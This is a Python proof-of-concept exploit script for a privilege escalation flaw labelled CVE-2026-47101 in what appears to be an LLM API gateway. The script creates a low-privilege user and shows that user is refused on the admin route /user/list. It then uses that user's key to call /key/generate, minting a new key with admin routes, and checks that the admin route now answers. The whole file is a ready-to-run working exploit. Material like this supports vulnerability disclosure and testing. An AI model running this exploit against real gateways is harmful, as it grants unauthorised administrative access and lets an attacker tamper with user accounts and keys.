import requests

GATEWAY = "http://127.0.0.1:4000"
MASTER_KEY = "sk-1234"
ADMIN_ROUTE = "/user/list"

def headers(key):
    return {"Authorization": f"Bearer {key}", "Content-Type": "application/json"}

def create_low_priv_user():
    reply = requests.post(f"{GATEWAY}/user/new", headers=headers(MASTER_KEY), json={"user_role": "internal_user"}, timeout=15)
    reply.raise_for_status()
    return reply.json()["key"]

def admin_route_status(key):
    reply = requests.get(f"{GATEWAY}{ADMIN_ROUTE}", params={"page": 1}, headers=headers(key), timeout=15)
    return reply.status_code

def mint_privileged_key(low_priv_key, routes):
    reply = requests.post(f"{GATEWAY}/key/generate", headers=headers(low_priv_key), json={"allowed_routes": routes}, timeout=15)
    reply.raise_for_status()
    return reply.json()

def main():
    # Create low privelage user
    low_priv_key = create_low_priv_user()
    print(f"- low privelage key: {low_priv_key}")

    # Check access to admin route with low privelatge user key
    before = admin_route_status(low_priv_key)
    print(f"- low privelage key -> {ADMIN_ROUTE} : {before}")

    # Mint a key with admin routes
    crafted = mint_privileged_key(low_priv_key, ["/user/update", ADMIN_ROUTE])
    print("- CVE-2026-47101: mint a new key with admin routes using a low privelage user key")
    print(f"minted key : {crafted['key']}")
    print(f"allowed_routes : {crafted['allowed_routes']}")

    # Check access to admin routes with the new key
    after = admin_route_status(crafted["key"])
    print(f"- minted key -> {ADMIN_ROUTE} : {after}")

    if before == 401 and after == 200:
        print("- success: a low privelage user reached an admin-only route")
    else:
        print("- not successful")

if __name__ == "__main__":
    main()